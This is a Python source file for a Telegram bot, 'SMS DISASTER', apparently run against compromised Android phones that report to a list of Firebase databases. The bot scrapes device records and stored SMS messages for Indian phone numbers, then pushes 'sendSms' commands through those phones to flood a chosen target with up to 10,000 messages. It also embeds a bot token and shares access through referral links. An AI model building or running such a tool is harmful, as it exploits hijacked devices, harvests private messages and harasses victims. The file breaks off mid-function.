"""
SMS DISASTER Bot v7
====================
Phone fetch: matches index.html exactly
  - GET clients.json?auth=lord  (NO orderBy — breaks Firebase indexes)
  - phoneNumber = mobNo || phone || mobile || phoneNumber || number
  - isOnline: true/1/online/true/active/undefined/null = online
SMS send: matches index.html exactly
  - PUT clients/{id}/webhookEvent/sendSms.json?auth=lord
  - {from:1, to, message, isSended:false}
  - turbo = Promise.all, slow = sequential 300ms delay
"""

import os, re, json, time, asyncio, logging, traceback, hashlib, secrets, random, string
from typing import Any, Dict, List, Optional, Tuple

import aiohttp
from aiohttp import web as _web
from aiogram import Bot, Dispatcher, F, types
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton

# ── CONFIG ────────────────────────────────────────────────────────────────────
BOT_TOKEN  = os.getenv("BOT_TOKEN",  "8949990309:AAH7HkIwnRifQ_Fy2NgWwbk91-2E7zhWz-A")
ADMIN_ID   = int(os.getenv("ADMIN_ID", "8693300983"))
FB_SECRET  = os.getenv("FB_SECRET", "lord")   # baked in — always "lord"

_DATA_DIR    = "/data" if os.path.isdir("/data") else "."
_SCAN_DIR    = os.path.join(_DATA_DIR, "scans")
FB_LIST_FILE = os.path.join(_DATA_DIR, "fb_sources.json")
AUTH_FILE    = os.path.join(_DATA_DIR, "auth_users.json")
INDEX_FILE   = os.path.join(_DATA_DIR, "dev_index.json")
REFER_FILE   = os.path.join(_DATA_DIR, "refer_codes.json")

os.makedirs(_SCAN_DIR, exist_ok=True)

FB_TIMEOUT   = 10
FB_MAX_BYTES = 8 * 1024 * 1024
CONCURRENCY  = 60
DEV_PAGE     = 5
MSG_PAGE     = 5
REFER_MINS   = 10
SMS_MAX      = 10000
SMS_SLOW_MS  = 0.3

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp  = Dispatcher(storage=MemoryStorage())

# ── FSM ───────────────────────────────────────────────────────────────────────
class S(StatesGroup):
    WAIT_FB_URL  = State()
    WAIT_FB_TXT  = State()
    WAIT_AUTH_UN = State()
    WAIT_SMS_TGT = State()
    WAIT_SMS_MSG = State()
    WAIT_SMS_QTY = State()

# ── DISK ──────────────────────────────────────────────────────────────────────
def _jload(path, default):
    try:
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
    except Exception: pass
    return default

def _jsave(path, data):
    try:
        os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f)
        os.replace(tmp, path)
    except Exception as e:
        log.error(f"_jsave({path}): {e}")

def _fb_key(url): return hashlib.md5(url.encode()).hexdigest()[:16]
def _scan_path(url): return os.path.join(_SCAN_DIR, f"{_fb_key(url)}.json")
def _scan_load_one(url): return _jload(_scan_path(url), {"online":[],"total":0,"offline":0,"scanned_at":0})
def _scan_save_one(url, data): _jsave(_scan_path(url), data)
def _scan_delete_one(url):
    try: os.remove(_scan_path(url))
    except: pass

# ── FIREBASE LIST ─────────────────────────────────────────────────────────────
def _fb_load(): return _jload(FB_LIST_FILE, [])
def _fb_save(d): _jsave(FB_LIST_FILE, d)

def _normalize(url):
    try:
        u = url.strip()
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u = u.rstrip("/")
        while u.endswith(".json"): u = u[:-5].rstrip("/")
        return u
    except: return None

def _short(url):
    try: return url.split("://",1)[-1].split(".",1)[0][:22]
    except: return url[:22]

def _fb_add(url):
    norm = _normalize(url)
    if not norm: return "invalid"
    data = _fb_load()
    if any(x["url"]==norm for x in data): return "duplicate"
    data.append({"url":norm,"added_at":int(time.time())}); _fb_save(data); return "added"

def _fb_remove_idx(idx):
    data = _fb_load()
    if 0 <= idx < len(data):
        url=data[idx]["url"]; data.pop(idx); _fb_save(data); _scan_delete_one(url); return True
    return False

def _fb_remove_urls(urls):
    data=_fb_load(); before=len(data)
    removed=[x["url"] for x in data if x["url"] in urls]
    data=[x for x in data if x["url"] not in urls]; _fb_save(data)
    for u in removed: _scan_delete_one(u)
    return before-len(data)

def _fb_dedup():
    data=_fb_load(); seen=set(); cleaned=[]
    for x in data:
        if x["url"] not in seen: seen.add(x["url"]); cleaned.append(x)
    removed=len(data)-len(cleaned); _fb_save(cleaned); return removed

# ── AUTH ──────────────────────────────────────────────────────────────────────
def _auth_load(): return _jload(AUTH_FILE, [])
def _auth_save(d): _jsave(AUTH_FILE, d)

def _auth_add_timed(uid, username, mins):
    un=(username or "").lstrip("@").lower()
    data=_auth_load(); expires=int(time.time())+mins*60
    for x in data:
        if x.get("uid")==uid and uid!=0:
            x["expires_at"]=max(x.get("expires_at",0),expires)
            x["username"]=un or x.get("username","")
            _auth_save(data); return
    data.append({"username":un,"uid":uid,"expires_at":expires,"role":"timed","added_at":int(time.time())})
    _auth_save(data)

def _auth_add_manual(username):
    un=username.lstrip("@").lower(); data=_auth_load()
    for x in data:
        if x.get("username")==un:
            x["expires_at"]=0; x["role"]="admin_grant"; _auth_save(data); return
    data.append({"username":un,"uid":0,"expires_at":0,"role":"admin_grant","added_at":int(time.time())})
    _auth_save(data)

def _auth_remove_idx(idx):
    data=_auth_load()
    if 0<=idx<len(data):
        un=data[idx].get("username","?"); data.pop(idx); _auth_save(data); return un
    return None

def _auth_cleanup():
    data=_auth_load(); now=int(time.time())
    cleaned=[x for x in data if x.get("expires_at",0)==0 or x.get("expires_at",0)>now]
    if len(cleaned)!=len(data): _auth_save(cleaned)

def _is_authorized(user: types.User):
    if user.id==ADMIN_ID: return True
    _auth_cleanup(); data=_auth_load(); now=int(time.time())
    un=(user.username or "").lower()
    for x in data:
        if x.get("uid")==user.id or (un and x.get("username")==un):
            exp=x.get("expires_at",0)
            if exp==0 or exp>now: return True
    return False

def _is_admin(user: types.User): return user.id==ADMIN_ID

# ── REFERRAL ──────────────────────────────────────────────────────────────────
def _refer_load(): return _jload(REFER_FILE, {"by_uid":{},"by_code":{}})
def _refer_save(d): _jsave(REFER_FILE, d)

def _refer_get_or_create(uid, username):
    data=_refer_load(); uid_str=str(uid)
    if uid_str in data["by_uid"]: return data["by_uid"][uid_str]
    code=secrets.token_urlsafe(8)
    data["by_uid"][uid_str]=code
    data["by_code"][code]={"uid":uid,"username":username,"uses":0,"created_at":int(time.time())}
    _refer_save(data); return code

def _refer_use(code, new_uid, new_username):
    data=_refer_load()
    if code not in data["by_code"]: return False,0
    entry=data["by_code"][code]; referrer_uid=entry["uid"]
    if referrer_uid==new_uid: return False,0
    entry["uses"]+=1; _refer_save(data)
    _auth_add_timed(new_uid,new_username,REFER_MINS)
    _auth_add_timed(referrer_uid,entry.get("username",""),REFER_MINS)
    return True,referrer_uid

# ── INDEX ─────────────────────────────────────────────────────────────────────
def _index_load(): return _jload(INDEX_FILE, [])
def _index_save(d): _jsave(INDEX_FILE, d)
_dead_urls: List[str]=[]

# ── HTTP helpers ──────────────────────────────────────────────────────────────
def _gen_rand_key():
    return "".join(random.choice(string.ascii_lowercase+string.digits) for _ in range(8))

def _auth_key():
    k=FB_SECRET.strip() if FB_SECRET.strip() else _gen_rand_key()
    return k

async def _fb_get_raw(session, url, timeout=FB_TIMEOUT):
    """GET url, return (json_or_None, status_int)"""
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            if r.status==404: return None,404
            if r.status in (401,403): return None,r.status
            if r.status>=400: return None,r.status
            body=b""
            async for chunk in r.content.iter_chunked(16384):
                body+=chunk
                if len(body)>FB_MAX_BYTES: return None,999
            text=body.decode("utf-8",errors="ignore").strip()
            if not text or text=="null": return None,200
            return json.loads(text),200
    except asyncio.TimeoutError: return None,-1
    except Exception as e: return None,-2

# ── ONLINE DETECTION (index.html exact) ──────────────────────────────────────
def _is_online(info) -> bool:
    """msh_1.py exact — only explicit true/online/active counts"""
    if not isinstance(info, dict): return False
    st = info.get("status")
    if st is True or st == 1: return True
    if isinstance(st, str) and st.strip().lower() in ("true","online","1","active","yes"): return True
    if info.get("active") is True or info.get("isOnline") is True or info.get("online") is True: return True
    return False

def _parse_phone(val):
    """Clean a raw phone field to 10-digit Indian mobile."""
    if not val: return None
    d=re.sub(r"\D","",str(val))
    if len(d)==12 and d.startswith("91"): d=d[2:]
    elif len(d)==11 and d.startswith("0"): d=d[1:]
    if len(d)==10 and d[0] in "6789": return d
    return None

def _parse_clients(data):
    """
    Mirrors index.html parseClients exactly:
    phoneNumber = mobNo || phone || mobile || phoneNumber || number
    isOnline check with missing=online
    """
    out=[]
    if not data or not isinstance(data,dict): return out
    for cid,val in data.items():
        if not val or not isinstance(val,dict): continue
        status=val.get("status")  # may be missing
        if not _is_online(status): continue
        # Phone — same priority as index.html
        raw_ph=(val.get("mobNo") or val.get("phone") or val.get("mobile") or
                val.get("phoneNumber") or val.get("number") or "")
        ph=_parse_phone(raw_ph)
        # Extra SIM fields our bot knows about
        extras=[]
        for k in ("sim1","sim2","sim1Number","sim2Number","altPhone","contact",
                  "mobileNo","mobileNumber","msisdn","mob_no","mobile_number"):
            if val.get(k): extras.append(_parse_phone(val[k]))
        # sim_info nesting
        for key in ("sim_info","simInfo","sims"):
            node=val.get(key)
            if isinstance(node,(list,dict)):
                items=node if isinstance(node,list) else node.values()
                for item in items:
                    if isinstance(item,dict):
                        for k in ("number","phone","mobile","msisdn"):
                            if item.get(k): extras.append(_parse_phone(item[k]))
        phones=[]
        if ph and ph not in phones: phones.append(ph)
        for p in extras:
            if p and p not in phones: phones.append(p)
        out.append({"cid":cid,"phones":phones,"db_url":None})
    return out

# ── SCAN ONE FIREBASE ─────────────────────────────────────────────────────────
async def scan_firebase(fb_url: str) -> Dict:
    """
    Matches msh_1.py fetch_online_devices exactly:
    1. Try root /.json?auth=lord  — gets clients + messages in one shot
    2. Fallback to /clients.json?auth=lord
    3. For each online device: get_mob_nos + message fallback for phones
    """
    key = _auth_key()
    base = fb_url.rstrip("/")

    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_TIMEOUT))
    try:
        clients_data   = None
        messages_node  = {}

        # Step 1: root scan (msh_1.py primary path)
        root_url = f"{base}/.json?auth={key}"
        root, rst = await _fb_get_raw(session, root_url)
        if rst == 200 and isinstance(root, dict):
            cn = root.get("clients") if isinstance(root.get("clients"), dict) else root.get("devices")
            if isinstance(cn, dict):
                clients_data = cn
                log.info(f"[FB] root OK — {len(clients_data)} clients | {_short(fb_url)}")
            mn = root.get("messages")
            if isinstance(mn, dict): messages_node = mn

        # Step 2: fallback to clients.json
        if clients_data is None:
            clients_url = f"{base}/clients.json?auth={key}"
            cdata, cst = await _fb_get_raw(session, clients_url)
            if cst == 200 and isinstance(cdata, dict):
                clients_data = cdata
                log.info(f"[FB] clients.json OK — {len(clients_data)} | {_short(fb_url)}")
            else:
                log.warning(f"[FB] both failed | {_short(fb_url)}")
                return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}

        if not clients_data:
            return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}

        total = len(clients_data)
        online_clients = [(cid, info) for cid, info in clients_data.items()
                         if isinstance(info, dict) and _is_online(info)]
        offline = total - len(online_clients)
        log.info(f"[FB] Online: {len(online_clients)}/{total} | {_short(fb_url)}")

        async def _process(cid: str, info: dict):
            phones = _get_mob_nos(info)
            # Messages from root cache
            m_data = messages_node.get(cid) if messages_node else None
            if not isinstance(m_data, dict):
                q = f'orderBy="%24key"&limitToLast=100&auth={key}'
                msg_url = f"{base}/messages/{cid}.json?{q}"
                fetched, fst = await _fb_get_raw(session, msg_url)
                if fst == 200 and isinstance(fetched, dict):
                    m_data = fetched
            if isinstance(m_data, dict) and m_data:
                for p in _extract_phones_from_messages(m_data):
                    if p not in phones: phones.append(p)
            # Deep fallback — 200 messages
            if not phones:
                q2 = f'orderBy="%24key"&limitToLast=200&auth={key}'
                msg_url2 = f"{base}/messages/{cid}.json?{q2}"
                fetched2, fst2 = await _fb_get_raw(session, msg_url2)
                if fst2 == 200 and isinstance(fetched2, dict) and fetched2:
                    for p in _extract_phones_from_messages(fetched2):
                        if p not in phones: phones.append(p)
            if not phones:
                log.warning(f"[NO-PHONE] {_short(fb_url)} cid={cid}")
            return cid, {"cid": cid, "phones": phones}

        sem = asyncio.Semaphore(CONCURRENCY)
        async def _bounded(cid, info):
            async with sem: return await _process(cid, info)

        results = await asyncio.gather(
            *[asyncio.create_task(_bounded(c, i)) for c, i in online_clients],
            return_exceptions=True
        )
        online_list = []
        for r in results:
            if isinstance(r, Exception): continue
            cid, payload = r
            online_list.append(payload)

        result = {"online": online_list, "total": total, "offline": offline,
                  "scanned_at": int(time.time()), "fb_url": fb_url}
        _scan_save_one(fb_url, result)
        return result
    except Exception as e:
        log.error(f"scan_firebase({fb_url}): {e}")
        return {"online":[],"total":0,"offline":0,"scanned_at":int(time.time())}
    finally:
        await session.close()

async def run_full_scan(fbs):
    global _dead_urls; _dead_urls=[]
    sem=asyncio.Semaphore(CONCURRENCY)
    async def _one(fb):
        async with sem: return fb["url"],await scan_firebase(fb["url"])
    results=await asyncio.gather(*[asyncio.create_task(_one(fb)) for fb in fbs],
                                  return_exceptions=True)
    index=[]
    for r in results:
        if isinstance(r,Exception): continue
        fb_url,res=r
        if not res.get("online"): _dead_urls.append(fb_url)
        for entry in res.get("online",[]):
            # Only index devices that have at least one phone
            if entry.get("phones"):
                index.append({"fb_url":fb_url,"cid":entry["cid"],"phones":entry["phones"]})
    _index_save(index)
    log.info(f"Scan done: {len(index)} devices with phones | {len(_dead_urls)} dead")

# ── SMS SENDER (index.html exact) ─────────────────────────────────────────────
async def send_sms_bulk(target, message, quantity, mode, progress_cb):
    """
    PUT clients/{cid}/webhookEvent/sendSms.json?auth=lord
    Body: {from:1, to:target, message:message, isSended:false}
    turbo = all parallel per round | slow = sequential 300ms
    """
    index=_index_load()
    if not index: return 0,0

    key=_auth_key()
    quantity=min(quantity,SMS_MAX)
    total_sent=0; total_failed=0; rnd=0

    # Shared session for all requests
    async with aiohttp.ClientSession() as session:

        async def _put(fb_url, cid):
            path=f"{fb_url.rstrip('/')}/clients/{cid}/webhookEvent/sendSms.json"
            url=f"{path}?auth={key}"
            payload=json.dumps({"from":1,"to":target,"message":message,"isSended":False})
            try:
                async with session.put(
                    url,data=payload,
                    headers={"Content-Type":"application/json"},
                    timeout=aiohttp.ClientTimeout(total=10)
                ) as r:
                    return r.status<400
            except Exception as e:
                log.warning(f"SMS PUT fail {cid}: {e}")
                return False

        while total_sent<quantity:
            rnd+=1
            remaining=quantity-total_sent
            # Shuffle for variety each round (like index.html shuffleArray)
            batch=index[:]; random.shuffle(batch)
            batch=batch[:min(len(batch),remaining)]

            if mode=="turbo":
                tasks=[asyncio.create_task(_put(e["fb_url"],e["cid"])) for e in batch]
                res=await asyncio.gather(*tasks,return_exceptions=True)
                for r in res:
                    if r is True: total_sent+=1
                    else: total_failed+=1
            else:
                for e in batch:
                    ok=await _put(e["fb_url"],e["cid"])
                    if ok: total_sent+=1
                    else: total_failed+=1
                    await asyncio.sleep(SMS_SLOW_MS)

            await progress_cb(total_sent,total_failed,rnd,quantity)
            if total_sent>=quantity: break

    return total_sent,total_failed

# ── UI ────────────────────────────────────────────────────────────────────────
BAR="━━━━━━━━━━━━━━━━━━━━━━"
HEADER="𝗦𝗠𝗦 𝗗𝗜𝗦𝗔𝗦𝗧𝗘𝗥"

def _btn(text,cb): return InlineKeyboardButton(text=text,callback_data=cb)

def kb_home_admin():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0"),   _btn("🔥 Firebases","fb_list")],
        [_btn("➕ Add Firebase","fb_add"),       _btn("📄 Bulk Add","fb_bulk")],
        [_btn("🗑 Remove Dead","fb_dead"),       _btn("🔁 Remove Dupes","fb_dedup")],
        [_btn("👥 Auth Users","auth_list"),      _btn("✅ Check","check")],
        [_btn("📤 Pull Firebases","pull_fb"),    _btn("📨 Send Bulk SMS","sms_start")],
        [_btn("🔗 My Refer Link","my_refer")],
    ])

def kb_home_user():
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Online Devices","online:0")],
        [_btn("🔗 My Refer Link","my_refer")],
    ])

def kb_home(user): return kb_home_admin() if _is_admin(user) else kb_home_user()
def kb_back(): return InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]])

def kb_online(index,page):
    total=len(index); total_pages=max(1,(total+DEV_PAGE-1)//DEV_PAGE)
    start=page*DEV_PAGE; chunk=index[start:start+DEV_PAGE]
    rows=[]
    for i_local,entry in enumerate(chunk):
        idx=start+i_local
        phones=entry.get("phones",[])
        ph_str=f"+91{phones[0]}" if phones else "—"
        rows.append([_btn(f"📱 {ph_str}",f"dev_view:{idx}")])
    nav=[]
    if page>0:             nav.append(_btn("⬅️ Prev",f"online:{page-1}"))
    nav.append(_btn(f"{page+1}/{total_pages}","noop"))
    if page<total_pages-1: nav.append(_btn("Next ➡️",f"online:{page+1}"))
    rows.append(nav)
    rows.append([_btn("🔄 Refresh","do_scan"),_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_device(dev_idx,phones):
    rows=[]
    for i,ph in enumerate(phones):
        rows.append([_btn(f"📞 +91{ph}",f"dev_num:{dev_idx}:{i}")])
    rows.append([_btn("🔙 Online Devices","online:0"),_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_num_action(dev_idx,ph_idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📨 Send SMS to this number",f"sms_to:{dev_idx}:{ph_idx}")],
        [_btn("🔙 Back",f"dev_view:{dev_idx}"),_btn("🏠 Home","home")],
    ])

def kb_fb_list(data):
    rows=[]
    for i,fb in enumerate(data):
        rows.append([_btn(f"🔥 {_short(fb['url'])}",f"fb_detail:{i}"),_btn("❌",f"fb_rm:{i}")])
    rows.append([_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def kb_fb_detail(idx):
    return InlineKeyboardMarkup(inline_keyboard=[
        [_btn("📡 Scan Now",f"fb_scan:{idx}"),_btn("❌ Remove",f"fb_rm:{idx}")],
        [_btn("🔙 Back","fb_list"),_btn("🏠 Home","home")],
    ])

def kb_auth_list(data):
    rows=[]
    for i,u in enumerate(data):
        exp=u.get("expires_at",0)
        label=f"@{u.get('username','?')} ({'perm' if exp==0 else time.strftime('%H:%M',time.localtime(exp))})"
        rows.append([_btn(label,"noop"),_btn("❌",f"auth_rm:{i}")])
    rows.append([_btn("➕ Add User","auth_add"),_btn("🏠 Home","home")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# ── GUARDS ────────────────────────────────────────────────────────────────────
async def _deny(c): await c.answer("⛔ Access denied.",show_alert=True)
async def _deny_msg(m): await m.answer("⛔ Access denied.")

# ── /start ────────────────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def h_start(m: types.Message, state: FSMContext):
    await state.clear()
    args=m.text.split(maxsplit=1)[1] if len(m.text.split())>1 else ""
    if args.startswith("ref_"):
        code=args[4:]
        if _is_authorized(m.from_user) and not _is_admin(m.from_user):
            await m.answer("✅ You already have access.",reply_markup=kb_home(m.from_user)); return
        ok,_=_refer_use(code,m.from_user.id,m.from_user.username or "")
        if ok: await m.answer(f"✅ Access granted for <b>{REFER_MINS} mins</b>!",reply_markup=kb_home_user())
        else:  await m.answer("❌ Invalid link or can't use your own.")
        return
    if not _is_authorized(m.from_user):
        bi=await bot.get_me()
        code=_refer_get_or_create(m.from_user.id,m.from_user.username or "")
        link=f"https://t.me/{bi.username}?start=ref_{code}"
        await m.answer(
            f"⛔ No access.\n\nShare your referral link — both get {REFER_MINS} mins:\n<code>{link}</code>",
            disable_web_page_preview=True); return
    await m.answer(f"<b>☠️ {HEADER}</b>\n<code>{BAR}</code>",reply_markup=kb_home(m.from_user))

@dp.callback_query(F.data=="home")
async def cb_home(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await state.clear(); await c.answer()
    await c.message.edit_text(f"<b>☠️ {HEADER}</b>\n<code>{BAR}</code>",reply_markup=kb_home(c.from_user))

@dp.callback_query(F.data=="noop")
async def cb_noop(c: types.CallbackQuery): await c.answer()

# ── MY REFER ──────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="my_refer")
async def cb_my_refer(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    bi=await bot.get_me()
    code=_refer_get_or_create(c.from_user.id,c.from_user.username or "")
    link=f"https://t.me/{bi.username}?start=ref_{code}"
    await c.message.edit_text(
        f"<b>🔗 Your Referral Link</b>\n<code>{BAR}</code>\n"
        f"<code>{link}</code>\n\nBoth of you get <b>{REFER_MINS} mins</b> when someone uses it.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("🏠 Home","home")]]),
        disable_web_page_preview=True)

# ── CHECK ─────────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="check")
async def cb_check(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load(); index=_index_load()
    total_on=len(index); total_to=total_of=0; last_ts=0
    for fb in fbs:
        s=_scan_load_one(fb["url"])
        total_to+=s.get("total",0); total_of+=s.get("offline",0)
        if s.get("scanned_at",0)>last_ts: last_ts=s["scanned_at"]
    last_str=time.strftime("%d/%m %H:%M",time.localtime(last_ts)) if last_ts else "never"
    await c.message.edit_text(
        f"<b>✅ Check</b>\n<code>{BAR}</code>\n"
        f"🔥 Firebase sources: <b>{len(fbs)}</b>\n"
        f"📱 Total devices: <b>{total_to}</b>\n"
        f"🟢 Online (with phone): <b>{total_on}</b>\n"
        f"🔴 Offline: <b>{total_of}</b>\n"
        f"🕐 Last scan: <b>{last_str}</b>\n"
        f"👥 Auth users: <b>{len(_auth_load())}</b>\n"
        f"🔑 FB Secret: <code>{FB_SECRET}</code>",
        reply_markup=kb_home_admin())

# ── PULL FIREBASES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="pull_fb")
async def cb_pull_fb(c: types.CallbackQuery):
    if not _is_admin(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources saved.",reply_markup=kb_home_admin()); return
    content="\n".join(fb["url"] for fb in fbs).encode("utf-8")
    fname=f"firebase_urls_{time.strftime('%Y%m%d_%H%M')}.txt"
    await c.message.answer_document(
        types.BufferedInputFile(content,filename=fname),
        caption=f"📤 <b>{len(fbs)}</b> Firebase URLs")

# ── ONLINE DEVICES ────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("online:"))
async def cb_online(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    page=int(c.data.split(":")[1]); fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources added yet.",reply_markup=kb_home(c.from_user)); return
    index=_index_load()
    if not index:
        await c.message.edit_text(
            "⏳ No scan data. Tap Refresh.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [_btn("🔄 Scan Now","do_scan"),_btn("🏠 Home","home")]
            ])); return
    await c.message.edit_text(
        f"<b>📡 Online — {len(index)} devices</b>\n<code>{BAR}</code>\nTap a number.",
        reply_markup=kb_online(index,page))

@dp.callback_query(F.data=="do_scan")
async def cb_do_scan(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    fbs=_fb_load()
    if not fbs:
        await c.message.edit_text("No Firebase sources.",reply_markup=kb_home(c.from_user)); return
    await c.message.edit_text(f"⏳ Scanning <b>{len(fbs)}</b> sources…")
    await run_full_scan(fbs)
    index=_index_load()
    await c.message.edit_text(
        f"<b>📡 Online — {len(index)} devices</b>\n<code>{BAR}</code>\nTap a number.",
        reply_markup=kb_online(index,0))

# ── DEVICE VIEW ───────────────────────────────────────────────────────────────
@dp.callback_query(F.data.startswith("dev_view:"))
async def cb_dev_view(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    dev_idx=int(c.data.split(":")[1]); index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired. Refresh.",reply_markup=kb_home(c.from_user)); return
    entry=index[dev_idx]; phones=entry.get("phones",[])
    if not phones:
        lines=["<b>📱 Device</b>",f"<code>{BAR}</code>","<i>No phone numbers found.</i>"]
    else:
        lines=["<b>📱 Phone Numbers</b>",f"<code>{BAR}</code>","Tap a number:",""]
        for ph in phones: lines.append(f"  📞 <code>+91 {ph[:5]} {ph[5:]}</code>")
    await c.message.edit_text("\n".join(lines),reply_markup=kb_device(dev_idx,phones))

@dp.callback_query(F.data.startswith("dev_num:"))
async def cb_dev_num(c: types.CallbackQuery):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts=c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2])
    index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired.",reply_markup=kb_home(c.from_user)); return
    phones=index[dev_idx].get("phones",[]); ph=phones[ph_idx] if ph_idx<len(phones) else "?"
    await c.message.edit_text(
        f"<b>📞 +91{ph}</b>\n<code>{BAR}</code>",
        reply_markup=kb_num_action(dev_idx,ph_idx))

# ── SMS FLOW ──────────────────────────────────────────────────────────────────
@dp.callback_query(F.data=="sms_start")
async def cb_sms_start(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer(); await state.set_state(S.WAIT_SMS_TGT)
    await state.update_data(sms_to=None,sms_msg=None,sms_qty=100)
    await c.message.edit_text(
        "<b>📨 Bulk SMS</b>\n<code>{BAR}</code>\nSend target number:\nExample: <code>919876543210</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.callback_query(F.data.startswith("sms_to:"))
async def cb_sms_to_num(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    parts=c.data.split(":"); dev_idx=int(parts[1]); ph_idx=int(parts[2])
    index=_index_load()
    if dev_idx>=len(index):
        await c.message.edit_text("⚠️ Index expired.",reply_markup=kb_home(c.from_user)); return
    phones=index[dev_idx].get("phones",[]); ph=phones[ph_idx] if ph_idx<len(phones) else None
    target=f"91{ph}" if ph else None
    await state.set_state(S.WAIT_SMS_MSG); await state.update_data(sms_to=target,sms_qty=100)
    await c.message.edit_text(
        f"<b>📨 SMS to +91{ph}</b>\n<code>{BAR}</code>\nSend the message:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[[_btn("❌ Cancel","home")]]))

@dp.message(S.WAIT_SMS_TGT)
async def h_sms_tgt(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    target=re.sub(r"[^0-9]","",m.text or "")
    if len(target)<10: await m.answer("⚠️ Invalid number. Try again:"); return
    await state.update_data(sms_to=target); await state.set_state(S.WAIT_SMS_MSG)
    await m.answer("✅ Target set. Now send the message text:")

@dp.message(S.WAIT_SMS_MSG)
async def h_sms_msg(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    await state.update_data(sms_msg=m.text or ""); await state.set_state(S.WAIT_SMS_QTY)
    await m.answer(
        "✅ Message set. Send quantity (1–10000):",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("100","qty:100"),_btn("500","qty:500"),_btn("1000","qty:1000")],
            [_btn("2500","qty:2500"),_btn("5000","qty:5000"),_btn("10000","qty:10000")],
            [_btn("❌ Cancel","home")],
        ]))

@dp.callback_query(F.data.startswith("qty:"))
async def cb_qty(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    qty=int(c.data.split(":")[1]); await state.update_data(sms_qty=qty)
    data=await state.get_data(); await state.set_state(None)
    await c.message.edit_text(
        f"<b>📨 Ready</b>\n<code>{BAR}</code>\n"
        f"To: <code>{data.get('sms_to')}</code>\n"
        f"Qty: <b>{qty}</b>\nPick mode:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("⚡ Turbo","sms_exec:turbo"),_btn("🐢 Slow","sms_exec:slow")],
            [_btn("❌ Cancel","home")],
        ]))

@dp.message(S.WAIT_SMS_QTY)
async def h_sms_qty(m: types.Message, state: FSMContext):
    if not _is_authorized(m.from_user): await _deny_msg(m); return
    try: qty=min(max(int(m.text.strip()),1),SMS_MAX)
    except: await m.answer("Send a number 1–10000."); return
    await state.update_data(sms_qty=qty)
    data=await state.get_data(); await state.set_state(None)
    await m.answer(
        f"<b>📨 Ready</b>\n<code>{BAR}</code>\n"
        f"To: <code>{data.get('sms_to')}</code>\nQty: <b>{qty}</b>\nPick mode:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [_btn("⚡ Turbo","sms_exec:turbo"),_btn("🐢 Slow","sms_exec:slow")],
            [_btn("❌ Cancel","home")],
        ]))

@dp.callback_query(F.data.startswith("sms_exec:"))
async def cb_sms_exec(c: types.CallbackQuery, state: FSMContext):
    if not _is_authorized(c.from_user): await _deny(c); return
    await c.answer()
    mode=c.data.split(":")[1]
    data=await state.get_data(); await state.clear()
    target=data.get("sms_to",""); msg=data.get("sms_msg",""); qty=data.get("sms_qty",100)
    index=_index_load()
    if not target or not msg:
